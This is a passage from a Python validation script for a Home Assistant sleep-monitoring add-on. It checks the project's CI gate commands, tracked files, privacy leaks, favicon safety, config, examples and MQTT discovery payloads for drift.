                "add a prefix translation for this tool to ci_run_pattern() "
                "rather than exempting the step from the derived gate list"
            )
        replacement, rest = "", conductor_command
    escaped = r"[ \t]+".join(re.escape(token) for token in rest.split())
    return r"\A[ \t]*" + replacement + escaped + r"[ \t]*\n?\Z"


def normalized_shell_commands(command: str) -> list[str]:
    """Split a `&&` chain into commands, collapsing only horizontal whitespace.

    Newlines and other control characters are deliberately NOT collapsed: the
    shell treats a newline as a command terminator, so folding one into a space
    would let a broken run command match a documented gate.
    """

    if any(character in command for character in "\n\r"):
        fail(
            ".conductor/settings.toml validation run must not contain newlines; "
            "the shell treats them as command terminators"
        )
    return [
        re.sub(r"[ \t]+", " ", part.strip())
        for part in command.split("&&")
        if part.strip()
    ]


def check_conductor_run_command(command: str) -> None:
    actual = normalized_shell_commands(command)
    expected = list(CONDUCTOR_REQUIRED_COMMANDS)
    if actual == expected:
        return

    # Counter (multiset) diff, not `in`-based set membership: a duplicated
    # gate (same command twice) has every element individually present in
    # both lists, so set-membership checks would find nothing missing or
    # unexpected and misdiagnose it as "order differs" instead of naming the
    # actual defect.
    actual_counts = collections.Counter(actual)
    expected_counts = collections.Counter(expected)
    details = []
    missing = sorted((expected_counts - actual_counts).elements())
    unexpected = sorted((actual_counts - expected_counts).elements())
    if missing:
        details.append("missing: " + ", ".join(missing))
    if unexpected:
        details.append("unexpected: " + ", ".join(unexpected))
    if not missing and not unexpected:
        details.append("gate order differs from the documented local pre-PR order")
    fail(
        ".conductor/settings.toml validation run must exactly match the "
        "documented local pre-PR gates (" + "; ".join(details) + "). "
        "Intentional new gates belong in CONDUCTOR_GATES in "
        "scripts/validate_repository.py, .github/workflows/ci.yml, "
        "CONTRIBUTING.md, and .github/PULL_REQUEST_TEMPLATE.md."
    )


def conductor_run_commands(text: str) -> list[str]:
    """Return every declared Conductor run command, parsed as real TOML.

    A hand-rolled line parser accepted decoys: text inside a multi-line string
    satisfied the guard even with no `run` key present. tomllib is stdlib on
    every Python this repo targets (CI pins 3.12; the add-on base image is 3.13).
    """

    try:
        settings = tomllib.loads(text)
    except tomllib.TOMLDecodeError as exc:
        fail(f".conductor/settings.toml is not valid TOML: {exc}")

    scripts = settings.get("scripts")
    if not isinstance(scripts, dict):
        fail(".conductor/settings.toml must define a [scripts] table")

    commands = []
    run = scripts.get("run")
    if isinstance(run, str):
        commands.append(run)
    elif isinstance(run, dict):
        # Two table forms are accepted: flat (`[scripts.run] command = "..."`)
        # and named (`[scripts.run.<name>] command = "..."`). Every other shape
        # must fail closed. Silently skipping an unrecognized entry made the
        # "exactly one command" check below count a filtered view, so an extra
        # runnable entry (a non-string command, or a stray key beside a valid
        # `command`) could sit alongside the one validated gate chain.
        for name, entry in sorted(run.items(), key=lambda item: str(item[0])):
            if name == "command":
                if not isinstance(entry, str):
                    fail(
                        ".conductor/settings.toml scripts.run.command must be a string"
                    )
                commands.append(entry)
            elif isinstance(entry, dict):
                command = entry.get("command")
                if not isinstance(command, str):
                    fail(
                        f".conductor/settings.toml scripts.run.{name} must "
                        "define a string command"
                    )
                commands.append(command)
                # args, options.cwd and available_in all change what actually
                # runs (or whether it runs locally at all), so an entry whose
                # command text matches the gate chain is not proof on its own.
                extra_keys = sorted(set(entry) - {"command"}, key=str)
                if extra_keys:
                    fail(
                        f".conductor/settings.toml scripts.run.{name} declares "
                        f"unvalidated key(s) {extra_keys}; args, options and "
                        "available_in change what Conductor actually executes, "
                        "so the gate chain would no longer be what runs"
                    )
            else:
                fail(
                    f".conductor/settings.toml scripts.run.{name} must be a "
                    "table defining a string command"
                )
    elif run is not None:
        fail(".conductor/settings.toml scripts.run must be a string or a table")

    if not commands:
        fail(".conductor/settings.toml must define a validation run command")
    if len(commands) != 1:
        fail(
            ".conductor/settings.toml must define exactly one validation run "
            "command so the checked gate cannot be bypassed"
        )
    return commands


def validate_conductor_settings(text: str | None = None) -> None:
    if text is None:
        path = ROOT / ".conductor/settings.toml"
        if not path.is_file():
            fail(".conductor/settings.toml is missing")
        text = path.read_text(encoding="utf-8")

    # conductor_run_commands() guarantees exactly one command, so the single
    # gate below is the only path: never "any command matches, so pass".
    check_conductor_run_command(conductor_run_commands(text)[0])


def git_tracked_paths() -> list[str]:
    """Return the prospective commit surface: tracked plus non-ignored new files."""

    try:
        result = subprocess.run(
            ["git", "ls-files", "--cached", "--others", "--exclude-standard", "-z"],
            cwd=ROOT,
            capture_output=True,
            text=True,
            check=False,
        )
    except OSError as exc:
        fail(f"unable to list repository candidate paths: {exc}")
    if result.returncode:
        detail = result.stderr.strip() or f"git exited with {result.returncode}"
        fail(f"unable to list repository candidate paths: {detail}")
    return [path for path in result.stdout.split("\0") if path]


def validate_tracked_paths(paths=None) -> None:
    tracked = sorted(set(git_tracked_paths() if paths is None else paths))
    tracked_set = set(tracked)
    published: dict[str, set[str]] = {}
    violations = []

    for rel in tracked:
        path = PurePosixPath(rel)
        parts = path.parts

        if rel in LOCAL_ONLY_FILES:
            violations.append(f"{rel}: local tool state must not be tracked")

        if path.name == ".DS_Store":
            violations.append(f"{rel}: .DS_Store must not be tracked")

        if parts and parts[0] == ".gstack":
            violations.append(
                f"{rel}: .gstack/ is generated local state and must not be tracked"
            )

        if parts and parts[0] == "videos":
            generated_dirs = {"renders", "snapshots"}.intersection(parts[1:])
            if generated_dirs:
                directory = sorted(generated_dirs)[0]
                violations.append(
                    f"{rel}: videos/**/{directory}/ artifacts must not be tracked"
                )
            if path.name == "VERIFICATION.md":
                violations.append(
                    f"{rel}: videos/**/VERIFICATION.md receipts must not be tracked"
                )
            if rel == "videos/gif-batch-verification.json":
                violations.append(
                    f"{rel}: generated batch verification must not be tracked"
                )

        suffix = path.suffix.lower()
        if suffix not in {".gif", ".mp4"}:
            continue
        if parts[:2] != ("assets", "feature-gifs") or len(parts) < 3:
            violations.append(
                f"{rel}: tracked GIF/MP4 binaries belong under assets/feature-gifs/"
            )
            continue

        published_path = PurePosixPath(*parts[2:])
        published_stem = published_path.with_suffix("").as_posix()
        published.setdefault(published_stem, set()).add(suffix)

    for published_stem, suffixes in sorted(published.items()):
        missing = sorted({".gif", ".mp4"} - suffixes)
        if missing:
            violations.append(
                f"assets/feature-gifs/{published_stem}: missing published "
                + " and ".join(missing)
            )

        source_stem = PurePosixPath(published_stem).name
        source_prefix = f"videos/{source_stem}/"
        if not any(rel.startswith(source_prefix) for rel in tracked_set):
            violations.append(
                f"assets/feature-gifs/{published_stem}: missing tracked source "
                f"under videos/{source_stem}/"
            )

    if violations:
        fail(
            "tracked repository path validation failed:\n"
            + "\n".join(f"  - {violation}" for violation in violations)
        )


def iter_text_files():
    for path in ROOT.rglob("*"):
        # validate_tracked_paths runs first and rejects any tracked copy.
        # Local overrides/caches are not authored publication inputs.
        if path.relative_to(ROOT).as_posix() in LOCAL_ONLY_FILES:
            continue
        if any(part in SKIP_DIRS for part in path.parts):
            continue
        if not path.is_file():
            continue
        if path.name == "Dockerfile" or path.suffix in TEXT_SUFFIXES:
            yield path


def parse_private_terms(text: str) -> tuple[str, ...]:
    """Read literal owner-maintained terms without publishing their values."""
    try:
        terms = json.loads(text)
    except json.JSONDecodeError:
        fail("private terms file must be a JSON array of nonempty strings")
    if not isinstance(terms, list) or not terms or any(
        not isinstance(term, str) or not term.strip() for term in terms
    ):
        fail("private terms file must be a nonempty JSON array of nonempty strings")
    return tuple(dict.fromkeys(terms))


def load_private_terms_file(path: Path) -> tuple[str, ...]:
    # A private inventory must not become another tracked source of the terms
    # it is meant to detect. Keep it outside this publication checkout.
    if path.resolve().is_relative_to(ROOT):
        fail("private terms file must be outside the repository checkout")
    try:
        text = path.read_text(encoding="utf-8")
    except (OSError, UnicodeError):
        fail("private terms file could not be read as UTF-8")
    return parse_private_terms(text)


def private_string_matches(
    rel: str,
    text: str,
    private_terms: tuple[str, ...] = (),
    *,
    include_generic: bool = True,
) -> list[str]:
    matches = []
    if include_generic:
        for label, pattern in PRIVATE_PATTERNS.items():
            if pattern.search(text):
                matches.append(label)
    # Regex-escaped punctuation is still a literal disclosure in source. Two
    # passes also cover a regex serialized inside a JSON string. These bounded
    # views do not decode every representation or replace publication review.
    views = {text.casefold()}
    unescaped = text
    for _ in range(2):
        unescaped = re.sub(r"\\([^\w\s])", r"\1", unescaped)
        views.add(unescaped.casefold())
    if any(term.casefold() in view for term in private_terms for view in views):
        matches.append("private inventory term")
    return matches


def check_private_strings_in_text(rel: str, text: str) -> None:
    matches = private_string_matches(rel, text)
    if matches:
        fail(f"{rel}: matched private strings: " + ", ".join(sorted(matches)))


def scan_private_strings(private_terms: tuple[str, ...] = ()) -> None:
    errors = []
    for path in ROOT.rglob(".env"):
        errors.append(
            f"{path.relative_to(ROOT)}: environment file must not be included"
        )
    for path in iter_text_files():
        rel = path.relative_to(ROOT)
        text = path.read_text(encoding="utf-8")
        # The generic signatures are necessarily present in this validator.
        # Owner-supplied terms still cover its complete source.
        for label in private_string_matches(
            str(rel), text, private_terms,
            include_generic=path.resolve() != Path(__file__).resolve(),
        ):
            errors.append(f"{rel}: matched {label}")
    if errors:
        fail("privacy scan failed:\n" + "\n".join(f"  - {err}" for err in errors))


def validate_yaml() -> None:
    for rel in [
        "repository.yaml",
        "aqara_fp2_sleep/config.yaml",
        "examples/sleep_tracking.yaml",
        "examples/dashboard-sleep.yaml",
        "examples/automations.yaml",
        "examples/recorder.yaml",
    ]:
        path = ROOT / rel
        with path.open() as handle:
            yaml.safe_load(handle)


def check_favicon(source: bytes, favicon: bytes) -> None:
    if favicon != source:
        fail(f"{FAVICON_PATH} must match {FAVICON_SOURCE} exactly")

    try:
        root = ET.fromstring(favicon)
    except ET.ParseError as exc:
        fail(f"{FAVICON_PATH} must be valid SVG XML: {exc}")

    if root.tag != "{http://www.w3.org/2000/svg}svg":
        fail(f"{FAVICON_PATH} must use the SVG root element")
    if root.get("viewBox") != FAVICON_VIEW_BOX:
        fail(f"{FAVICON_PATH} must use viewBox {FAVICON_VIEW_BOX!r}")

    favicon_text = favicon.decode("utf-8")
    if "@import" in favicon_text:
        fail(f"{FAVICON_PATH} must not load external styles or assets")
    for reference in re.findall(r"url\(\s*['\"]?([^'\")\s]+)", favicon_text):
        if not reference.startswith("#"):
            fail(f"{FAVICON_PATH} must not load external styles or assets")

    for element in root.iter():
        tag = element.tag.rsplit("}", 1)[-1]
        if tag in {"image", "script", "foreignObject"}:
            fail(f"{FAVICON_PATH} must not embed external content")
        for attribute, value in element.attrib.items():
            name = attribute.rsplit("}", 1)[-1]
            if name in {"href", "src"} and not value.startswith("#"):
                fail(f"{FAVICON_PATH} must not reference external assets")


def validate_favicon() -> None:
    source_path = ROOT / FAVICON_SOURCE
    favicon_path = ROOT / FAVICON_PATH
    if not source_path.is_file():
        fail(f"{FAVICON_SOURCE} is missing")
    if not favicon_path.is_file():
        fail(f"{FAVICON_PATH} is missing")
    check_favicon(source_path.read_bytes(), favicon_path.read_bytes())


def check_managed_file_manifest(text: str) -> None:
    """Keep the managed-file inventory synchronized with its local bytes."""
    try:
        manifest = json.loads(text)
    except json.JSONDecodeError:
        fail("managed-file manifest must be valid JSON")
    files = manifest.get("files") if isinstance(manifest, dict) else None
    if not isinstance(files, dict) or not files:
        fail("managed-file manifest must contain a nonempty files object")
    for name, expected in files.items():
        if (
            not isinstance(name, str)
            or Path(name).is_absolute()
            or ".." in Path(name).parts
            or not isinstance(expected, str)
            or re.fullmatch(r"[0-9a-f]{64}", expected) is None
        ):
            fail("managed-file manifest contains an invalid path or digest")
        path = (ROOT / name).resolve()
        if not path.is_relative_to(ROOT):
            fail("managed-file manifest path must remain inside the repository")
        try:
            actual = hashlib.sha256(path.read_bytes()).hexdigest()
        except OSError:
            fail(f"managed file is unavailable: {name}")
        if actual != expected:
            fail(f"managed-file manifest digest differs: {name}")


def validate_managed_file_manifest() -> None:
    check_managed_file_manifest(
        (ROOT / ".config/commit-lint/MANIFEST.json").read_text(encoding="utf-8")
    )


def check_dashboard_preview(fixture_text: str, svg_text: str) -> None:
    """Bind the documentation illustration to its constructed input source."""
    spec = importlib.util.spec_from_file_location(
        "sleepradar_dashboard_preview", ROOT / "scripts/build_dashboard_preview.py"
    )
    if spec is None or spec.loader is None:
        fail("could not load the dashboard preview builder")
    builder = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(builder)
    try:
        expected = builder.build_svg(json.loads(fixture_text))
    except (ValueError, KeyError, TypeError, AttributeError):
        fail("dashboard preview fixture must contain supported constructed values")
    if svg_text != expected:
        fail("dashboard preview SVG differs from its constructed fixture")


def validate_dashboard_preview() -> None:
    check_dashboard_preview(
        (ROOT / DASHBOARD_PREVIEW_FIXTURE).read_text(encoding="utf-8"),
        (ROOT / DASHBOARD_PREVIEW_SVG).read_text(encoding="utf-8"),
    )


def validate_addon_config(config=None) -> None:
    if config is None:
        config = yaml.safe_load((ROOT / "aqara_fp2_sleep/config.yaml").read_text())
    required = {"name", "version", "slug", "description", "arch", "options", "schema"}
    missing = sorted(required - set(config))
    if missing:
        fail(f"add-on config missing required keys: {', '.join(missing)}")

    watchdog = config.get("watchdog")
    if watchdog is not None:
        if not isinstance(watchdog, str) or not WATCHDOG_URL_PATTERN.match(watchdog):
            fail(
                "add-on watchdog must be a health-check URL string, not a "
                "boolean restart toggle"
            )

    options = config["options"]
    schema = config["schema"]
    if set(options) != set(schema):
        fail("add-on options and schema keys differ")

    if options["subject_id"] != "":
        fail("subject_id default must be blank")
    if options["aqara_username"] != "" or options["aqara_password"] != "":
        fail("Aqara credential defaults must be blank")
    if options["mqtt_node_id"] != "aqara_fp2_sleep":
        fail("mqtt_node_id default changed unexpectedly")

    # Supervisor reads the per-add-on CHANGELOG.md (not the repo-root one) to
    # render the "what's new" changelog in the add-on store UI, and shows
    # "no changelog found" if it's missing or doesn't cover the current
    # version — see aqara_fp2_sleep/CHANGELOG.md.
    addon_changelog = ROOT / "aqara_fp2_sleep/CHANGELOG.md"
    if not addon_changelog.exists():
        fail(
            "aqara_fp2_sleep/CHANGELOG.md is missing (Supervisor reads this, not the repo-root CHANGELOG.md)"
        )
    version = config["version"]
    if f"## {version}" not in addon_changelog.read_text():
        fail(
            f"aqara_fp2_sleep/CHANGELOG.md has no entry for the current version {version}"
        )


def validate_run_script(text=None) -> None:
    if text is None:
        text = (ROOT / "aqara_fp2_sleep/run.sh").read_text()
    if "bashio::exit.nok" in text:
        fail(
            "aqara_fp2_sleep/run.sh must slow-exit via startup_failure(), "
            "not bashio::exit.nok"
        )
    expected_cooldown = (
        'export STARTUP_FAILURE_COOLDOWN="${STARTUP_FAILURE_COOLDOWN:-30}"'
    )
    if expected_cooldown not in text:
        fail(
            "aqara_fp2_sleep/run.sh must export STARTUP_FAILURE_COOLDOWN with "
            "the canonical 30s default for Python"
        )
    if (
        "startup_failure()" not in text
        or 'sleep "${STARTUP_FAILURE_COOLDOWN}" &' not in text
    ):
        fail(
            "aqara_fp2_sleep/run.sh is missing the interruptible startup_failure helper"
        )
    if 'trap \'kill "${sleep_pid}"' not in text:
        fail("aqara_fp2_sleep/run.sh startup_failure sleep must be interruptible")
    for message in [
        "No MQTT service available",
        "aqara_username and aqara_password are required.",
        "subject_id is required.",
    ]:
        if f'startup_failure "{message}' not in text:
            fail(f"aqara_fp2_sleep/run.sh does not slow-exit for: {message}")


def validate_examples() -> None:
    examples = list((ROOT / "examples").glob("*.yaml"))
    if not examples:
        fail("no example YAML files found")
    # These examples are wired to the add-on's default sensor IDs and the
    # documented neutral occupancy boundary. Automations still require
    # PLACEHOLDER_ values for user-specific devices.
    fully_wired = {"recorder.yaml", "sleep_tracking.yaml", "dashboard-sleep.yaml"}
    # Allow the add-on's own entities (aqara_fp2_sleep_*) and the example
    # template helpers defined in sleep_tracking.yaml (fp2_*). Any other real
    # entity ID in a common domain is a foreign/private entity that must be a
    # PLACEHOLDER instead. Service calls (service: light.turn_on) share the
    # domain.name shape, so lines invoking services are skipped.
    entity_domains = (
        "sensor|binary_sensor|light|switch|climate|vacuum|lock|cover|"
        "media_player|camera|fan|humidifier|number|select|person|"
        "device_tracker|input_[a-z]+"
    )
    entity_id = re.compile(rf"\b(?:{entity_domains})\.[a-z0-9_]+")
    service_line = re.compile(r"^\s*(?:-\s*)?(?:service|action):")
    for path in examples:
        text = path.read_text()
        if path.name not in fully_wired and "PLACEHOLDER_" not in text:
            fail(f"{path.relative_to(ROOT)} must use PLACEHOLDER_* entity IDs")
        for line in text.splitlines():
            if service_line.match(line):
                continue
            for match in entity_id.finditer(line):
                value = match.group(0)
                object_id = value.split(".", 1)[1]
                if value == OCCUPANCY_ENTITY or object_id.startswith(
                    ("aqara_fp2_sleep_", "fp2_")
                ):
                    continue
                fail(
                    f"{path.relative_to(ROOT)} contains a non-placeholder "
                    f"entity id {value}: {line.strip()}"
                )


def validate_discovery_payloads() -> None:
    install_import_stubs()
    module_path = ROOT / "aqara_fp2_sleep/aqara_fp2_sleep_poller.py"
    spec = importlib.util.spec_from_file_location("poller", module_path)
    if spec is None or spec.loader is None:
        fail("could not load poller module")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)

    if module.NODE != "aqara_fp2_sleep":
        fail(f"unexpected default MQTT node id: {module.NODE}")
    if module.DEVICE["name"] != "Aqara FP2 Sleep Monitor":
        fail("unexpected default device name")

    object_ids = []
    default_entity_ids = []
    for sensor in module.SENSORS:
        payload = module.discovery_payload(*sensor)
        json.dumps(payload)
        object_ids.append(payload["object_id"])
        if "default_entity_id" not in payload:
            fail(
                "discovery payload missing default_entity_id (required for HA ≥2026.4)"
            )
        default_entity_ids.append(payload["default_entity_id"])
        if private_string_matches("discovery payload", json.dumps(payload)):
            fail("discovery payload contains private/local naming")
        if payload.get("force_update") is not True:
            fail(
                "discovery payload missing force_update: true (needed so the "
                "SleepRadar Card's last_updated-based stale badge doesn't "
                "false-positive on unchanged readings)"
            )

    expected = EXPECTED_OBJECT_IDS
    if set(object_ids) != expected:
        fail(f"unexpected discovery object ids: {sorted(object_ids)}")
    expected_entity_ids = {f"sensor.{oid}" for oid in expected}
    if set(default_entity_ids) != expected_entity_ids:
        fail(f"unexpected discovery default_entity_ids: {sorted(default_entity_ids)}")

    problem_entity_id = f"binary_sensor.{module.PROBLEM_OBJECT_ID}"
    validate_card_default_entities(
        module.NODE, expected_entity_ids, problem_entity_id
    )
    check_recorder_entities(
        (ROOT / "examples/recorder.yaml").read_text(),
        expected_entity_ids,
        problem_entity_id,
    )


def validate_card_default_entities(
    poller_node_id, published_entity_ids, published_problem_entity_id
) -> None:
    """The card's default entities must be a subset of what the add-on
    actually publishes, using the same default mqtt_node_id."""
    card_path = ROOT / "card/sleepradar-card.js"
    if not card_path.exists():
        fail("card/sleepradar-card.js is missing")
    text = card_path.read_text()

    node_match = re.search(r'DEFAULT_NODE_ID\s*=\s*"([^"]+)"', text)
    if not node_match:
        fail("card/sleepradar-card.js: could not find DEFAULT_NODE_ID")
    card_node_id = node_match.group(1)
    if card_node_id != poller_node_id:
        fail(
            f"card DEFAULT_NODE_ID ({card_node_id!r}) does not match the "
            f"add-on's default mqtt_node_id ({poller_node_id!r})"
        )

    suffixes_match = re.search(r"ENTITY_SUFFIXES\s*=\s*\{(.*?)\}", text, re.DOTALL)
    if not suffixes_match:
        fail("card/sleepradar-card.js: could not find ENTITY_SUFFIXES")
    suffixes = re.findall(
        r'["\']?([A-Za-z0-9_]+)["\']?\s*:\s*"([^"]+)"', suffixes_match.group(1)
    )
    if not suffixes:
        fail("card/sleepradar-card.js: ENTITY_SUFFIXES has no entries")

    card_entity_ids = {f"sensor.{card_node_id}_{suffix}" for _, suffix in suffixes}
    unpublished = card_entity_ids - published_entity_ids
    if unpublished:
        fail(
            "card/sleepradar-card.js references default entities the add-on "
            f"does not publish: {sorted(unpublished)}"
        )

    # The diagnostic entity is not in ENTITY_SUFFIXES (it is a binary_sensor,
    # not a vitals sensor), so it needs its own drift check. Without one, a
    # rename on either side degrades the card back to the generic "no data
    # yet" text with nothing failing.
    problem_match = re.search(r'PROBLEM_SUFFIX\s*=\s*"([^"]+)"', text)
    if not problem_match:
        fail("card/sleepradar-card.js: could not find PROBLEM_SUFFIX")
    if "binary_sensor.${nodeId}_${PROBLEM_SUFFIX}" not in text:
        fail(
            "card/sleepradar-card.js must build its diagnostic entity id as "
            "binary_sensor.${nodeId}_${PROBLEM_SUFFIX}"
        )
    card_problem_entity = f"binary_sensor.{card_node_id}_{problem_match.group(1)}"
    if card_problem_entity != published_problem_entity_id:
        fail(
            f"card diagnostic entity ({card_problem_entity!r}) does not match "
            f"the one the add-on publishes ({published_problem_entity_id!r})"
        )


def install_import_stubs() -> None:
    """Allow static payload checks without installing runtime-only packages."""
    if "paho.mqtt.client" not in sys.modules:
        paho = types.ModuleType("paho")
        paho_mqtt = types.ModuleType("paho.mqtt")
        paho_client = types.ModuleType("paho.mqtt.client")
        paho_client.CallbackAPIVersion = types.SimpleNamespace(VERSION2=object())
        paho_client.Client = object
        sys.modules["paho"] = paho
        sys.modules["paho.mqtt"] = paho_mqtt
        sys.modules["paho.mqtt.client"] = paho_client

    if "Crypto.PublicKey.RSA" not in sys.modules:
        crypto = types.ModuleType("Crypto")
        crypto_public_key = types.ModuleType("Crypto.PublicKey")
        crypto_rsa = types.ModuleType("Crypto.PublicKey.RSA")
        crypto_hash = types.ModuleType("Crypto.Hash")
        crypto_md5 = types.ModuleType("Crypto.Hash.MD5")
        crypto_cipher = types.ModuleType("Crypto.Cipher")
        crypto_pkcs = types.ModuleType("Crypto.Cipher.PKCS1_v1_5")

        crypto_rsa.importKey = lambda key: key
        crypto_md5.new = lambda value: types.SimpleNamespace(hexdigest=lambda: "")
        crypto_pkcs.new = lambda key: types.SimpleNamespace(encrypt=lambda value: b"")

        sys.modules["Crypto"] = crypto
        sys.modules["Crypto.PublicKey"] = crypto_public_key
        sys.modules["Crypto.PublicKey.RSA"] = crypto_rsa
        sys.modules["Crypto.Hash"] = crypto_hash
        sys.modules["Crypto.Hash.MD5"] = crypto_md5
        sys.modules["Crypto.Cipher"] = crypto_cipher
        sys.modules["Crypto.Cipher.PKCS1_v1_5"] = crypto_pkcs


def load_poller_module(name: str):
    """Import a fresh copy of the poller under `name`.

    Fresh per call so module-level monkeypatching in one check cannot leak
    into the next. Anything a check patches on a *shared* object (the stubbed
    paho module, the real urllib) still has to be restored by that check.
    """
    install_import_stubs()
    module_path = ROOT / "aqara_fp2_sleep/aqara_fp2_sleep_poller.py"
    spec = importlib.util.spec_from_file_location(name, module_path)
    if spec is None or spec.loader is None:
        fail(f"could not load poller module for {name}")
    module = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(module)
    return module


def _code_label_pairs(block: str) -> dict:
    return {
        int(code): label
        for code, label in re.findall(r"(\d+)\s*:\s*['\"]([^'\"]+)['\"]", block)
    }


def _int_list(fragment: str) -> list:
    return [int(n) for n in re.findall(r"\d+", fragment)]


def check_ghost_vitals_evidence(fixture_text: str, readme_text: str) -> None:
    check_private_strings_in_text(GHOST_VITALS_FIXTURE, fixture_text)
    if re.search(r"\b20\d{2}-\d{2}-\d{2}(?:[T ][0-9:.+-Z]+)?\b", fixture_text):
        fail(f"{GHOST_VITALS_FIXTURE} must not contain absolute timestamps")
    if re.search(
        r"\b(?:sensor|binary_sensor|device_tracker|person)\.[a-z0-9_]+\b",
        fixture_text,
    ):
        fail(f"{GHOST_VITALS_FIXTURE} must not contain Home Assistant entity IDs")

    try:
        data = json.loads(fixture_text)
    except json.JSONDecodeError as exc:
        fail(f"{GHOST_VITALS_FIXTURE} must be valid JSON: {exc}")
    if not isinstance(data, dict):
        fail(f"{GHOST_VITALS_FIXTURE} root must be an object")
    if data.get("schema_version") != 2:
        fail(f"{GHOST_VITALS_FIXTURE} schema_version must be 2")
    if data.get("evidence_kind") != "synthetic_regression":
        fail(f"{GHOST_VITALS_FIXTURE} must remain an authored synthetic regression")
    construction = data.get("construction")
    if not isinstance(construction, str) or (
        "not recorded sensor data" not in construction
    ):
        fail(f"{GHOST_VITALS_FIXTURE} must state its synthetic construction")
    if set(data) != {
        "schema_version", "evidence_kind", "construction", "occupancy",
        "samples", "recorder_note",
    }:
        fail(f"{GHOST_VITALS_FIXTURE} contains unsupported fields")

    occupancy = data.get("occupancy")
    if occupancy != {
        "source_kind": "independent_binary_sensor",
        "continuous_state": "empty",
    }:
        fail(f"{GHOST_VITALS_FIXTURE} occupancy must stay independently empty")

    samples = data.get("samples")
    if not isinstance(samples, list) or not samples:
        fail(f"{GHOST_VITALS_FIXTURE} samples must be a nonempty list")
    for sample in samples:
        if not isinstance(sample, dict) or set(sample) != {
            "sleep_state", "heart_rate_bpm", "respiration_rate_per_minute",
        }:
            fail(f"{GHOST_VITALS_FIXTURE} sample shape drifted")
        if (
            type(sample["sleep_state"]) is not int
            or sample["sleep_state"] not in ASLEEP_CODES
        ):
            fail(f"{GHOST_VITALS_FIXTURE} samples must use indicative stage codes")
        for field in ("heart_rate_bpm", "respiration_rate_per_minute"):
            if type(sample[field]) is not int or sample[field] <= 0:
                fail(f"{GHOST_VITALS_FIXTURE} vital samples must be positive integers")
    if {sample["sleep_state"] for sample in samples} != ASLEEP_CODES:
        fail(f"{GHOST_VITALS_FIXTURE} must cover every indicative stage")
    for field in ("heart_rate_bpm", "respiration_rate_per_minute"):
        if len({sample[field] for sample in samples}) < 2:
            fail(f"{GHOST_VITALS_FIXTURE} must cover changing {field} values")
    if not any(a == b for a, b in zip(samples, samples[1:])):
        fail(f"{GHOST_VITALS_FIXTURE} must cover repeated samples")

    recorder_note = data.get("recorder_note")
    if not isinstance(recorder_note, str) or not (
        "force_update" in recorder_note
        and re.search(r"\b(?:duplicate|repeated)\b", recorder_note, re.IGNORECASE)
    ):
        fail(f"{GHOST_VITALS_FIXTURE} must explain force_update duplicate events")

    section = re.search(
        r"## Sleep State Codes(.*?)(?:\n## |\Z)", readme_text, re.DOTALL
    )
    if not section:
        fail("README.md: could not find Sleep State Codes section")
    evidence_text = section.group(1)
    required_tokens = [
        GHOST_VITALS_FIXTURE,
        "synthetic regression fixture",
        "not recorded sensor data",
        "changing and repeated",
        "force_update",
    ]
    missing = [token for token in required_tokens if token not in evidence_text]
    if missing:
        fail(
            "README.md ghost-vitals evidence contract is missing: " + ", ".join(missing)
        )


def validate_ghost_vitals_evidence() -> None:
    fixture = (ROOT / GHOST_VITALS_FIXTURE).read_text(encoding="utf-8")
    readme = (ROOT / "README.md").read_text(encoding="utf-8")
    check_ghost_vitals_evidence(fixture, readme)


def strip_js_comments(text: str) -> str:
    """Drop JS comments so source-text guards cannot be satisfied by prose.

    Only comments are removed, never string literals: several guarded fragments
    are themselves string literals (e.g. `return "In bed - stage unknown";`).
    The `(?<!:)` guard keeps `https://` inside a URL from being treated as the
    start of a line comment.
    """

    without_blocks = re.sub(r"/\*.*?\*/", "", text, flags=re.DOTALL)
    return re.sub(r"(?<!:)//[^\n]*", "", without_blocks)


def check_card_phase_semantics(text: str) -> None:
    block = re.search(r"const PHASES\s*=\s*\{(.*?)\}", text, re.DOTALL)
    if not block:
        fail("card/sleepradar-card.js: could not find the PHASES map")
    phases = _code_label_pairs(block.group(1))
    if phases != LEGACY_UNGATED_PHASES:
        fail(
            "card/sleepradar-card.js legacy ungated PHASES drifted from "
            f"published behavior: {phases}"
        )

    in_bed = re.search(r"IN_BED_SLEEP_CODES\s*=\s*new Set\(\[([^\]]*)\]\)", text)
    if not in_bed:
        fail("card/sleepradar-card.js: could not find IN_BED_SLEEP_CODES")
    if set(_int_list(in_bed.group(1))) != set(IN_BED_CODES):
        fail(
            "card/sleepradar-card.js IN_BED_SLEEP_CODES drifted: "
            f"{sorted(_int_list(in_bed.group(1)))}"
        )

    gated_contract = {
        "occupied code 0": ('if (occupancyConfirmed && code === 0) return "In bed";'),
        "occupied codes 1/2": 'return "In bed — stage unknown";',
        "direct self-reference rejection": (
            "if (Object.values(this._entityIds).includes(entity))"
        ),
        "non-string override rejection": 'if (typeof override !== "string")',
        "occupied_states cannot span both binary states": (
            'normalizedStates.includes("on") && normalizedStates.includes("off")'
        ),
    }
    # Matched against comment-stripped source. A bare substring search over the
    # raw file passes when the expected text sits in a comment while the real
    # logic is gutted -- the contract this guard exists to enforce could be
    # deleted with CI staying green. Executable behavior is pinned separately by
    # tests/sleepradar-card.test.js; this check is drift detection on top.
    executable = strip_js_comments(text)
    missing = [
        label
        for label, fragment in gated_contract.items()
        if fragment not in executable
    ]
    if missing:
        fail(
            "card/sleepradar-card.js gated occupancy contract is missing: "
            + ", ".join(missing)
        )


def check_readme_phase_table(text: str) -> None:
    section = re.search(r"## Sleep State Codes(.*?)(?:\n## |\Z)", text, re.DOTALL)
    if not section:
        fail("README.md: could not find the '## Sleep State Codes' section")
    # The table has two data columns and BOTH are contracts. Validating only the
    # last one let the legacy column drift away from the card's PHASES map with
    # CI green, so the legacy column is now pinned to its machine-checkable
    # source instead of being documentation nobody checks.
    expected_gated = dict(LEGACY_UNGATED_PHASES)
    expected_gated.update(
        {
            0: "In bed; not measuring",
            1: "In bed — stage unknown",
            2: "In bed — stage unknown",
        }
    )
    parsed_legacy = {}
    parsed_gated = {}
    for line in section.group(1).splitlines():
        if not line.strip().startswith("|"):
            continue
        cells = [c.strip() for c in line.strip().strip("|").split("|")]
        code_match = re.fullmatch(r"`(\d+)`", cells[0]) if cells else None
        if not code_match:
            continue
        if len(cells) != 3:
            fail(
                "README.md Sleep State Codes table must have a code column, a "
                f"legacy column, and a gated column: {cells}"
            )
        parsed_legacy[int(code_match.group(1))] = cells[1]
        parsed_gated[int(code_match.group(1))] = cells[2]
    if parsed_legacy != LEGACY_UNGATED_PHASES:
        fail(
